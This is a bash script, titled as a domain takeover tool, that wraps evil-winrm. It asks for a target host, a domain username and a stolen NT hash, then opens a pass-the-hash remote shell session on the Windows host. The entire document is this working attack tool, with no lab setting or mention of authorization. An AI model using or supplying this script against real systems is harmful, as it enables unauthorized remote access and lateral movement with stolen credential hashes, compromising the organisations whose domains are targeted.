#!/usr/bin/env bash

set -Eeuo pipefail
umask 077

# ============================================================
# Evil-WinRM Domain Takeover
# ============================================================

if ! command -v evil-winrm >/dev/null 2>&1; then
    echo "[!] evil-winrm is not installed."
    echo "[!] Install evil-winrm before running this script."
    exit 1
fi

echo "=========================================="
echo "     EVIL-WINRM DOMAIN ACCESS"
echo "=========================================="
echo

read -r -p "Target domain or host: " DOMAIN
if [[ -z "$DOMAIN" ]]; then
    echo "[!] Target domain or host cannot be empty."
    exit 1
fi

read -r -p "Domain username: " ACCOUNT
if [[ -z "$ACCOUNT" ]]; then
    echo "[!] Domain username cannot be empty."
    exit 1
fi

read -r -s -p "NT hash: " HASH
echo
if [[ -z "$HASH" ]]; then
    echo "[!] NT hash cannot be empty."
    exit 1
fi

echo
echo "=========================================="
echo " CONNECTION CONFIGURATION"
echo "=========================================="
echo "Target:   $DOMAIN"
echo "Username: $ACCOUNT"
echo

echo "[*] Starting evil-winrm session..."

set +e
evil-winrm -i "$DOMAIN" -u "$ACCOUNT" -H "$HASH"
STATUS=$?
set -e

unset HASH

echo
if [[ $STATUS -ne 0 ]]; then
    echo "[!] evil-winrm session failed."
    echo "[!] Check credentials, network connectivity, DNS, and permissions."
    exit "$STATUS"
fi

echo "=========================================="
echo " EVIL-WINRM SESSION COMPLETED"
echo "=========================================="